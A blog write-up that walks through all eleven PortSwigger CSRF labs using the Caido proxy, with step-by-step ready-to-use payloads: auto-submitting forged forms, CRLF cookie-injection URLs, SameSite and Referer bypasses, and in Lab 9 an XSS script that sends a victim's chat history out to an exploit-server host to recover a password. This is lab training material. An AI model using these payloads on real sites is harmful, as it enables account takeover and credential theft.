# I Solved All 11 PortSwigger CSRF Labs Using Caido (No Burp Suite)

- **Source URL:** https://medium.com/@muhammad-ayan-cyber/i-solved-all-11-portswigger-csrf-labs-using-caido-no-burp-suite-7cb689ff31bc
- **Fetched from:** https://medium.com/feed/@muhammad-ayan-cyber
- **Fetched:** 2026-12-17
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15051 (id 15051)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
Step-by-step Caido solutions for every CSRF lab: token bypasses, SameSite tricks and Referer flaws. No paid tools needed.

**Disclaimer:** *This write-up is for educational purposes only. All attacks are done on Portswigger Web Security Academy labs, which are made to be attacked legally. Do not use these techniques on any website or system unless you have clear, written permission from its owner.*

**What is Cross-Site Request Forgery (CSRF)?**

CSRF is a vulnerability where an attacker makes the browser of authenticated user to send a request without letting the user know about it. This attack works because browsers automatically attach cookies to request going to a website. The website then authenticates the request due to its valid session cookie even though it was triggered by a malicious page.

**Why is it dangerous?**

This is dangerous because hacker do not need to hack anything. Victim’s own browser does the work. The nature of app will determine what action he can take, such as changing the password or email address of user, transferring money, changing account settings, etc. The worst-case is that it leads to full account takeover and if the victim is an admin then the whole website or application is at risk.

**Types and bypasses of CSRF:**

CSRF could be carried out via a basic GET link or image tag, a hidden auto-submitting form that uses the POST method, or via login CSRF. However, even when websites implement these security measures, they do not always work. CSRF tokens can be evaded either by changing the HTTP request method, deleting the token, using a previously used token by the attacker, or planting a fake cookie when the CSRF token is associated with a non-session cookie or duplicated in one. Same site cookies can be avoided using method override, client-side redirect attack, vulnerable sibling domain, and Chrome’s limited lifetime for cookies.

**How to prevent it?**

A valid cookie does not make a request trustworthy by itself. CSRF protection is achieved using unpredictable CSRF tokens linked to the user, session, which must be validated on all requests modifying the state of the system, regarding of their HTTP verb. Cookies must user the SameSite=Strick or Lax attribute, but this is not enough for sensitive operations, such as changing emails or passwords.

### Getting Started with Caido

Before solving labs let me tell you about caido.

**What is Caido?**Caido is a free, lightweight web security auditing toolkit. It sits in between you browser and the website you visit, so you can see, edit and replay each request. It is a free alternative of Burp Suite, and runs on Windows, Linux and MacOS.

**Steps required to setup:**

1. **Install Caido:** Download it for your operating system from the [official quickstart](https://docs.caido.io/app/quickstart/).
2. **Create an instance and a project:** Log in, create an instance, then a project, using the [setup guide](https://docs.caido.io/app/quickstart/setup).
3. **Import the CA certificate:** This lets Caido read HTTPS traffic, which the PortSwigger labs use. Follow the [certificate guide](https://docs.caido.io/app/guides/ca_certificate_importing).

Then set the proxy in your browser and launch the instance and visit a website to see that HTTP history shows requests. You are all done now.

Launch caido and create a new project. Now lets start solving without wasting time.

### Lab 1: CSRF Vulnerability with No Defenses

**What the lab is about**This website change email feature do not have a CSRF protection. There is no token or any other thing that verify that from where is the request coming. So, taking advantage of this any website can make the logged-in user’s browser to make that email change request.

#### Step 1: Open the Lab

Start the lab in your browser where proxy is set. Click **My Account** and then login with credentials wiener:peter

Click Log in.

#### Step 2: Change your email and capture the request

Type a new email like **test@test.com** then click update email and capture that request in Caido.

Open HTTP history in caido and find the request with POST and change email. As you can see in below picture.

#### Step 3: Send it to Replay and inspect it

Right Click the request and send to replay. You can choose default collection or make your own. It’s on you.

At the bottom of the request body there is only one parameter: 

**email=test%40test.com**

There is no CSRF token protecting the request.

#### Step 4: Confirm the weakness

Change the body to **email=hacker%40evil.com** and click send. If you get a 302 response it means server accepts a plain POST from anyone with a valid session.

#### Step 5: Build the exploit

Go to Exploit Server in the lab.

After opening exploit server scroll till bottom and paste this in body box (replace the lab ID with your own by copying from url bar of lab. Lab id will start from 0 )

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="hacker@evil.com">

\</form>

\<script>document.forms\[0\].submit();\</script>

The form made inside this website will not be visible. The script will submit it as soon as the page loads. So, no need for the victim to click anything just send him this website URL.

#### Step 6: Test, then deliver

Click Store, then View exploit. Your own email will change. It means exploit works. Go back and Deliver exploit to victim to solve the lab. As here we cannot send it to someone so exploit server will behave like the victim for us. Click deliver exploit but remember use your own lab id.

Congratulations, You solved your first CSRF lab.

### Lab 2: CSRF where token validation depends on request method

**What the lab is about**This website is using a CSRF token, but only checks it on POST requests. If you try same request with GET the server will not check that.

#### Step 1: Open the lab

Now start the lab and click My Account then Log in with credentials **wiener: peter.**

#### Step 2: Change your email and capture the request

Change email to **test@test.com and capture request in caido.**

This time you can see there are two parameters, email and csrf:

#### Step 3: Send it to Replay

Right click the request above and send to replay, then Default Collection. Open Replay tab.

#### Step 4: Prove the token is checked on POST

In replay tab change some characters of csrf token and send request again and the server will reject it due to invalid token. So, it means this POST request is enforcing token.

#### Step 5: Switch the request to GET

Now reset the request and edit the raw request in Replay. 

Remove first line from POST and change to GET. Change first line to the line below.

GET /my-account/change-email?email=hacker%40evil.com HTTP/1.1

Delete the last line of body and csrf token that was highlighted above. Remove that full line. 

Since the GET has no body so remove the Content-Type and Content-Length headers, also origin.

Now send request and you will see the 302 response.

It means GET is vulnerable.

#### Step 6: Build the exploit

Write this exploit with your lab id that is on address bar of lab.

\<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="hacker2@evil.com">

\</form>

\<script>document.forms\[0\].submit();\</script>

As this form has no method it will send a GET request and will add our email in url in a email parameter. Use a different email so change is visible.

#### Step 7: Test, then deliver

Click Store and View exploit. Your own email on My account will change to hacker2@evil.com. Go back and Deliver exploit to victim.

Congratulations, You solved your second lab.

### Lab 3: CSRF where token validation depends on token being present

**What this lab is about**This website uses CSRF token but I think the developer is on attacker’s side. He wrote the code in this way that server will check those requests that come with a token. If the token is not there at all then the server will skip the check and the benefit to us is to just remove the csrf token and attack will work.

#### Step 1: Open the lab

Start the lab, Click My Account and login with credentials given in lab.

#### Step 2: Change your email and find the request

Then change email to test@test.com and capture that POST request like I showed you previously. The body of that request has two parameters of CSRF token and email.

#### Step 3: Send it to Replay

Right Click and send it to replay like before and head over to **Replay** tab.

#### Step 4: Check that the token really is checked

Change few characters of csrf token and send request and see that error comes for invalid token. So, it means website is checking the request so try next step that is interesting.

#### Step 5: Remove the token completely

Now delete the whole csrf parameter, including the & in front of it. Only this be written on last line **email=hacker%40evil.com**Send it now and if you get 302 response then it means it worked. The server never looked for a token so it had nothing to reject.

#### Step 6: Build the exploit

Click Go to Exploit Server and write this in Body box. Change your lab ID with your address bar that is written on top.

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="hacker3@evil.com">

\</form>

\<script>document.forms\[0\].submit();\</script>

Like I said before change the email so you know that it worked.

#### Step 7: Test it, then deliver it

Click Store then View Exploit. Your own email on My Account should change to hacker3@evil.com. After it go back and click deliver Exploit.

Congratulations, You solved your 3rd Lab.

### Lab 4: CSRF Where Token Is Not Tied to User Session

**What this lab is about**This website will check CSRF token, but never asks whose token it is. Means it only checks that token is valid. So an attacker can easily login with their own account, take a valid token from it, and use it to login from some other person account. The tokens are single-use, so every attempt needs a fresh one.

#### Credentials You can use for this Lab

wiener:peter is the main account, and the one the exploit's token comes from.

carlos:montoya is the second account, used in a private window to prove the token isn't tied to a session.

#### Step 1: Open the lab and log in as wiener

Start the Lab, Click My Account and Login as Wiener and Peter.

#### Step 2: Focus on Email Change Request

Change your email once, then find the request POST /my-account/change-email in HTTP history. You will see that the body of that request has the email and token.

#### Step 3: Grab a token without using it

Reload My Account and in https history find the request GET /my-account?id=wiener . Open it’s response and look for the hidden form field. Copy the value. Don’t submit the form with it, or the token is gone.

#### Step 4: Prove the token is not tied to a session (carlos)

Open a private window in the same proxied browser, Go to the lab and login as carlos:montoya. Change his email once like you did for wiener. Use a different email. In Caido, find carlos Post request of chanme-email. You can tell it apart from wiener’s by the different **session** cookie. Send it to R**eplay**.

Replace carlos CSRF value with the token you copied from wiener’s page. Now click Send. A 302 response will mean that the server accepted wiener token on carlos session. 

That request used up wiener’s token, so you’ll need a new one.

#### Step 5: Get a fresh token

Go back to wiener’s window, reload My account, and copy the new token from the response of GET my-account?id=wiener just like Step 3. Do not submit the form.

#### Step 6: Build the exploit

Click **Go to exploit server** on lab and paste the below code into body box and you know that to **swap your lab id** and your **fresh token**.

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="hacker4@evil.com">

\<input type="hidden" name="csrf" value="YOUR-FRESH-TOKEN">

\</form>

\<script>document.forms\[0\].submit();\</script>

Use a different email in exploit then your own, because the website will not accept an address that’s already taken.

#### Step 7: Store it and deliver it

Click Store and then Deliver exploit to victim.

Congratulations, You solved your 3rd Lab.

### Lab 5: CSRF Where Token Is Tied to Non-Session Cookie

**What this lab is about**The site uses a CSRF token, but it checks that token against a separate cookie called csrfKey, not against your session. So a matching token and csrfKey pair from any account is accepted with any session.

#### Step 1: Start lab and login

Start the lab, Click My Account and login with **wiener:peter**.

#### Step 2: Capture the email change request in caido

Change your email, find post request of change email in HTTP History in Caido and send it to **Replay**. The body has a token and the Cookie Header carries two cookies, session and csrfKey.

#### Step 3: Find out what each cookie does

In Replay, test one at a time. Change the **session** cookie and send: you get logged out, so **session** controls login. Change the **csrfKey** cookie and send: you stay logged in but get **Invalid CSRF token**. So **csrfKey** belongs to the CSRF check and may not be tied to your session. If you get logged out while testing, log in again and send a fresh request to Replay.

Change CSRF key and see this happened.

#### Step 4: Prove a pair works on another account (carlos)

Open a private windows in the same browser, log in with credentials **carlos:montoya** . Change email from this carlos account, capture the post request of email change and send that request to **Replay.** 

Replace Carlos **csrfkey** cookie and csrf token value with wiener. Now send this. If you get a 302 response it means these pairs worked on carlos session. Keep wiener values for the exploit.

#### Step 5: Find a way to plant the cookie

Run a search in the lab e.g. search **test** and find GET /?search=test in HTTP history and then send that Request to Replay. The response will copy your search term into a Set-Cookie header (LastSearchTerm). The search has no CSRF protection, so a link can make the victim’s browser set cookies. adding %0d%0a (a line break) will let you start your own header. 

Test this path in Replay:

/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-CSRFKEY%3b%20SameSite=None

Go on lab home page and search test and then change email on wiener account and copy the csrfKey and csrf token from the new request.

#### Step 6: Build the exploit

Write the below code in body box of exploit server of the lab. user your lab ID, wiener’s csrfKey and csrf token. The \<img> loads the search URL , fails as an image and onerror then submits the form. There is no normal auto-submit script, because otherwise that would fire before the cookie exists.

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="hacker5@evil.com">

\<input type="hidden" name="csrf" value="YOUR-CSRF-TOKEN">

\</form>

\<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=YOURCSRFKEY%3b%20SameSite=None" onerror="document.forms\[0\].submit()">

Remember to use the new csrf token and key from the new update email post request as mentioned above. Also use your own LAB id.

Click Store then Deliver Exploit to victim in exploit server after writing this and remember to change the placehelders with the told values in the above code. If lab is not solved after this just grab a fresh pair from a wiener session and update the exploit. Then try again.

### Lab 6: CSRF Where Token Is Duplicated in Cookie

**What this lab is about**The website uses the double submit method; it places a token into a cookie and into the form and only verifies whether the two tokens are identical. However, it does not verify whether the token has been generated by the server.

Thus, the hacker can generate an arbitrary value, set it as a cookie, and send it within the form. Just like in Lab 5,the process of planting takes place via the search box.

#### Step 1: Open the lab

Open the lab, Login as wiener:peter.

#### Step 2: Capture the email change request

Change your email once, capture that request on HTTP history in caido and send that POST request to **Replay.** The body has a csrf value, and the cookie header has a csrf cookie. You can see that those both are of same value.

#### Step 3: Confirm it only compares those two

Change the csrf value only in the body and click Send. You will get Invalid CSRF token in response. This makes it confirm. You can see as both csrf values were not same so it gave error.

#### Step 4: Find the cookie-injection point

Make a search in lab searchbox e.g. search for a word like **test**. Find the GET request of search=test and send that to Replay. Now look the response. The search term appears in a Set-Cookie: LastSearchTerm=… header. The search has no CSRF protection, so it can set cookies in the victim’s browser.

#### Step 5: Test planting a fake csrf cookie

Send this path in Replay. The response should contain Set-Cookie: csrf=fake:

/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None

You can also rechange email so it should be added to request. Then send that post request of change email to Replay.

#### Step 6: Build the exploit

Open exploit server on lab, and paste this in body box.

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="hacker6@evil.com">

\<input type="hidden" name="csrf" value="fake">

\</form>

\<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%

20SameSite=None" onerror="document.forms\[0\].submit();">

#### Step 7: Test, then deliver

Click Store and deliver to victim to solve the lab. Change values in above exploit according to your lab.

### Lab 7: SameSite Lax Bypass via Method Override

#### Step 1: Open the lab

Start the lab, Login with credentials like wiener:peter.

#### Step 2: Change email and capture request

Change the email adn capture the post request of change email. Send it to Replay. You can see there is no csrf token and only email.

#### Step 3: Change the POST request to GET request

Change the first line of the request to the line below.

GET /my-account/change-email?email=foo%40web-security-academy.net&\_method=POST HTTP/1.1

**Delete the following lines from request.** 

email=…

content-Type

Content-Length

Now click Send. You will see 302 response. And your email on My account is now **foo@web-security-academy.net**.

- **405 “Method Not Allowed”:** you left out &\_method=POST.
- **302 to /login:** your session expired. Log in again and redo steps.

#### Step 4: Solve Lab

Go in lab exploit server and paste the following script in body box.

\<script>

document.location = "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned7@evil.com&\_method=POST";

\</script>

Replace lab id with your lab id. Click Store and deliver exploit. Wait 10 seconds then refresh lab page. It should be solved.

### Lab 8: SameSite Strict bypass via client-side redirect

#### Step 1: Start the lab

Start the lab, login as wiener:peter.

#### Step 2: Change Email and capture request

Change the email and capture the POST request of change email. Send it to Replay. Now edit the POST request to GET like you did previously. Change first POST line to the line below.

GET /my-account/change-email?email=foo%40web-security-academy.net&submit=1 HTTP/1.1

Delete the **Content-Type** and **Content-Length**. Click **Send**.

A **302** response will mean that endpoint accepts **GET**, which is the whole reason this attack will work. A **405** response means you left out &submit=1.

#### Step 3: Check the redirect trick

In the lab browser where you are logged in, open this URL with your lab id.

https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account

You see the confirmation page, and after about 3 seconds you land on My account. This proves the postID parameter controls where the redirect goes.

#### Step 4: Do the Exploit

In body box, type this script with your lab ID. Then store and deliver exploit.

\<script>

document.location = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned8%40evil.com%26submit=1";

\</script>

### Lab 9: SameSite Strict bypass via sibling domain

**Note:** I changed the solution so it works in caido. I send the stolen data to your exploit server instead of Burp Collaborator, and the script encodes itself so you don’t have to.

#### Step 1: Start Lab

Start lab, Open **Live Chat,** send a message, then refresh the page. The chat reloads its history, which is what we’ll steal from the victim.

#### Step 2: HTTP history

In caido http history, click any response for a script or image file a path under /resources/ . Look for this header.

Access-Control-Allow-Origin: https://cms-YOUR-LAB-ID.web-security-academy.net

The cms-… address is the sibling domain. Open it in your browser. It’s a login page.

#### Step 3: Test

Test it by pasting this into your browser’s address bar. Use your lab ID.

https://cms-YOUR-LAB-ID.web-security-academy.net/login?username=%3Cscript%3Ealert(1)%3C%2Fscript%3E&password=x

An alert box will pop up. This is the XSS flaw: the username is printed on the page unchanged, and a plaink link can trigger it. Click ok. You will see this.

#### Step 4: Exploit

Go to exploit server and copy your exploit server’s address from address bar. It will be something like :

**exploit-0a12…..exploit-server.net**

Now paste the following script in body in exploit server. Replace placeholder values with your lab id form lab address bar and your exploit server id.

\<script>

var lab = "YOUR-LAB-ID";

var exfil = "https://YOUR-EXPLOIT-SERVER-HOST/steal?msg=";

var payload = "\<script>" +

"var ws = new WebSocket('wss://" + lab + ".web-security-academy.net/chat');" +

"ws.onopen = function(){ ws.send('READY'); };" +

"ws.onmessage = function(e){ fetch('" + exfil + "' + encodeURIComponent(e.data), {mode:'no-cors'}); };" +

"\<\/script>";

document.location = "https://cms-" + lab + ".web-security-academy.net/login?username=" + encodeURIComponent(payload) + "&password=anything";

\</script>

Do not change the \<\/script> with the backslash. Just copy past eteh exact script and only add your lab id and exploit address from exploit address bar and lab address bar.

Click store and Deliver exploit to victim. 

Wait 10 seconds, reload the **Access log**, and find the new GET /steal?msg=… lines. These hold the victim’s chat history.

Look for a message that mentions carlos and gives a password. The text is URL-encoded, so spaces show as %20, but the password itself is readable.

In my case password is **50foiqmzds7r03rfx841** And my name is

**Carlos**
Because Hal Pline’s message says “No problem carlos, it’s …”

Go to lab My account page, log out and log in as carlos with that password.

### Lab 10: CSRF where Referer validation depends on header being present

#### Step 1: Start the Lab

**Start the lab**, Login as wiener:peter. Change your email once, and capture the POST request of change email. Send that request to Replay. Look at the headers: there is a Referer line pointing to your My account page. 

**Break the Referer.** Change the domain in the Referer line to something else, like [https://evil.com/](https://evil.com/) and click Send. You get Invalid referer header. So, the check exists. 

**Delete the Referer.** Remove the whole Referer line, keep everything else (Host, Cooke and the body). Now click send.

You will see a 302 response code.

#### Step 2: Solve the Lab

Paste this exploit in exploit server body box. Use your lab id.

\<html>

\<head>

\<meta name="referrer" content="no-referrer">

\</head>

\<body>

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="pwned10@evil.com">

\</form>

\<script>document.forms\[0\].submit();\</script>

\</body>

\</html>

Click Store and Deliver exploit. Wait 10 secons and refresh lab page. It shoulf say solved.

### Lab 11: CSRF with broken Referer validation

You nearly made it. Just last left. One advice is to do further research on these so you get the core advantage of it.

Now start the lab. Login with wiener:peter credentials. Change email once, and capture that POST request and send that to Replay.

**Wrong Domain:** Change the Referer to [https://evil.com/](https://evil.com/) and click Send. You get Invalid referer header. 

**No Referer:** Delete the whole Referer line and send. It’s also rejected. This is the difference from Lab 10 we solved previously. 

**Lab domain hidden in the query string:** Set the Referer line to this, with your lab ID, and send.

Referer: https://arbitrary-incorrect-domain.net?YOUR-LAB-ID.web-security-academy.net

You Should see 302, so the site accepts any Referer that has its own domain somewhere in it.

#### Lab Solve

Open the exploit server. 

In **Head box** keep the existing lines and add thsi as a new line at the bottom. Note the double r in **Referrer.**

Referrer-Policy: unsafe-url

Browsers normally cut the query string out of the Referer, and this line stops that.

In body box and paste this. Change lab id with your.

\<html>

\<body>

\<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">

\<input type="hidden" name="email" value="pwned11@evil.com">

\</form>

\<script>

history.pushState("", "", "/?YOUR-LAB-ID.web-security-academy.net");

document.forms\[0\].submit();

\</script>

\</body>

\</html>

Click Store and Deliver exploit. Wait 10 seconds and refresh lab page. It should be solved.

### **Congratulations on completing all 11 CSRF labs with Caido instead of BurpSuite**🎉

*If you have any feedback or questions, drop them in the comments below. Follow me and stay connected. Happy Hunting!*
